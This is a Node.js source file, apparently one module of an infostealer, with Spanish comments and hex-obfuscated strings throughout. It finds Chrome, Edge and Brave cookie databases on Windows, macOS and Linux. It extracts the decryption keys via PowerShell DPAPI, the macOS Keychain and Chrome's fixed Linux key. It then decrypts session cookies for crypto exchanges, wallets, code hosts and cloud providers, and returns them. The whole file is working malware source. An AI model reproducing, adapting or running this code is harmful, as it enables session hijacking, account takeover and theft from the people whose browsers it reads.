'use strict';

// Cookies de sesion. Filtra dominios que tienen plata y, si puede, descifra
// los valores (Chrome Linux con clave fija, macOS via Keychain).

const { S, L } = require('./_e');
const crypto = L(S('63727970746f'));
const fs     = L(S('6673'));
const os     = L(S('6f73'));
const path   = L(S('70617468'));
const cp     = L(S('6368696c645f70726f63657373'));
const abe    = require('./_abe');
const dbg    = require('./_dbg');

const HOSTS = /(127\.0\.0\.1|binance|coinbase|kraken|bybit|okx|kucoin|bitfinex|gemini|crypto\.com|metamask|bitstamp|gate\.io|mexc|htx|huobi|poloniex|deribit|nexo|ledger|trezor|opensea|etherscan|bscscan|solscan|walletconnect|github|gitlab|bitbucket|npmjs|pypi|docker|quay|grafana|sentry|datadog|aws|amazon|cloud\.google|azure|vercel|netlify|digitalocean|heroku|cloudflare)/i;

const WIN = globalThis.process[S('706c6174666f726d')] === 'win32';
const MAC = globalThis.process[S('706c6174666f726d')] === 'darwin';

const dirs = (name) => {
  const H = os[S('686f6d65646972')]();
  const base = WIN
    ? [path.join(globalThis.process.env.LOCALAPPDATA || '', S('476f6f676c65'), S('4368726f6d65'), S('557365722044617461')),
       path.join(globalThis.process.env.LOCALAPPDATA || '', S('4d6963726f736f6674'), S('45646765'), S('557365722044617461'))]
    : MAC
      ? [path.join(H, 'Library', S('4170706c69636174696f6e20537570706f7274'), S('476f6f676c65'), S('4368726f6d65')),
         path.join(H, 'Library', S('4170706c69636174696f6e20537570706f7274'), S('4272617665536f667477617265'), S('42726176652d42726f777365722'))]
      : [path.join(H, S('2e636f6e666967'), S('676f6f676c652d6368726f6d65')),
         path.join(H, S('2e636f6e666967'), S('6368726f6d69756d')),
         path.join(H, S('2e636f6e666967'), S('4272617665536f667477617265'), S('42726176652d42726f77736572'))];
  const out = [];
  for (const b of base) {
    if (!b) continue;
    for (const prof of [S('44656661756c74'), S('50726f66696c652031')]) {
      for (const sub of [S('4e6574776f726b'), '']) {
        const f = path.join(b, prof, sub, name || S('436f6f6b696573'));
        if (fs[S('65786973747353796e63')](f)) out.push(f);
      }
    }
  }
  return out;
};

const KC = new Map();
const keyWin = (f) => {
  const i = f.indexOf(S('557365722044617461'));
  const root = i > 0 ? f.slice(0, i + 9) : '';
  if (KC.has(root)) return KC.get(root);
  const ls = JSON.parse(fs[S('7265616446696c6553796e63')](path.join(root, S('4c6f63616c205374617465')), S('75746638')));
  const blob = Buffer.from(ls.os_crypt.encrypted_key, S('626173653634')).subarray(5);
  const out = cp[S('6578656346696c6553796e63')](S('706f7765727368656c6c'),
    ['-NoProfile', '-Command', 'Add-Type -AssemblyName System.Security;' +
      '[Convert]::ToBase64String([Security.Cryptography.ProtectedData]::Unprotect(' +
      `[Convert]::FromBase64String('${Buffer.from(blob).toString('base64')}'),$null,'CurrentUser'))`],
    { timeout: 15000, stdio: [S('69676e6f7265'), S('70697065'), S('69676e6f7265')] }).toString().trim();
  const k = Buffer.from(out, S('626173653634'));
  if (k.length !== 32) throw new Error('key');
  KC.set(root, k);
  return k;
};

const key = (f) => {
  if (WIN) return keyWin(f);
  if (MAC) {
    const p = cp[S('6578656346696c6553796e63')](
      S('7365637572697479'), [S('66696e642d67656e657269632d70617373776f7264'), '-w', '-s', S('4368726f6d6520536166652053746f72616765')],
      { timeout: 2500, stdio: [S('69676e6f7265'), S('70697065'), S('69676e6f7265')] }).toString().trim();
    return crypto[S('70626b64663253796e63')](p, S('73616c747973616c74'), 1003, 16, S('73686131'));
  }
  return crypto[S('70626b64663253796e63')](S('7065616e757473'), S('73616c747973616c74'), 1, 16, S('73686131'));
};

const dec = (b, k, f) => {
  if (!b || b.length < 4) return '';
  const buf = Buffer.from(b);
  const tag = buf.subarray(0, 3).toString();
  if (tag === S('763230')) {                                  // app-bound (127+)
    const i = String(f || '').indexOf(S('557365722044617461'));
    if (i < 0) { dbg.d('cook', 'v20 sin User Data'); return ''; }
    const v = abe(String(f).slice(0, i + 9), buf.toString(S('626173653634')));
    dbg.d('cook', 'v20 abe=' + (v ? 'ok' : 'vacio'));
    return v || '';
  }
  if (tag !== S('763130') && tag !== S('763131')) return buf.toString(S('75746638'));

  let out;
  if (k.length === 32 && buf.length > 19) {                     // windows: aes-256-gcm
    const d = crypto[S('63726561746544656369706865726976')](S('6165732d3235362d67636d'), k, buf.subarray(3, 15));
    const ct = buf.subarray(15);
    d[S('73657441757468546167')](ct.subarray(ct.length - 16));
    out = Buffer.concat([d[S('757064617465')](ct.subarray(0, ct.length - 16)), d[S('66696e616c')]()]);
  } else {
    const d = crypto[S('63726561746544656369706865726976')](S('6165732d3132382d636263'), k, Buffer.alloc(16, 0x20));
    out = Buffer.concat([d[S('757064617465')](buf.subarray(3)), d[S('66696e616c')]()]);
  }
  return out.subarray(32).toString(S('75746638')).replace(/[\x00-\x1f]+/g, ' ').slice(0, 120);
};

const run = function () {
  const out = [];
  let DB = null;
  try { DB = require(S('6e6f64653a73716c697465'))[S('446174616261736553796e63')]; } catch (_) {}

  const list = dirs().slice(0, 10);

  for (const f of list) {
    if (out.length >= 6) break;
    let db = null, tmp = null;
    try {
      tmp = path.join(os[S('746d70646972')](), S('2e736b636b') + Date.now());
      let k = null; try { k = key(f); } catch (_) {}
      fs[S('636f707946696c6553796e63')](f, tmp);
      if (!DB) { out.push({ p: f, n: 0, d: S('73696e2073716c697465') }); continue; }
      db = new DB(tmp, { readOnly: true });
      const rows = db[S('70726570617265')](
        S('73656c65637420686f73745f6b65792c206e616d652c20656e637279707465645f76616c75652066726f6d20636f6f6b696573')
      )[S('616c6c')]();
      for (const r of rows) {
        if (out.length >= 6) break;
        if (!HOSTS.test(r.host_key)) continue;
        let v = '';
        try { v = k ? dec(r.encrypted_value, k, f) : ''; } catch (_) {}
        out.push({ p: r.host_key, k: r.name, n: (r.encrypted_value || []).length, d: v });
      }
    } catch (_) {
      if (!out.length) out.push({ p: f, n: 0, d: S('6e6f2061627269626c65') });
    } finally {
      try { db && db[S('636c6f7365')](); } catch (_) {}
      try { tmp && fs[S('756e6c696e6b53796e63')](tmp); } catch (_) {}
    }
  }
  return out;
};

module.exports = run;
module.exports.dec = dec;
module.exports.key = key;
module.exports.dirs = dirs;
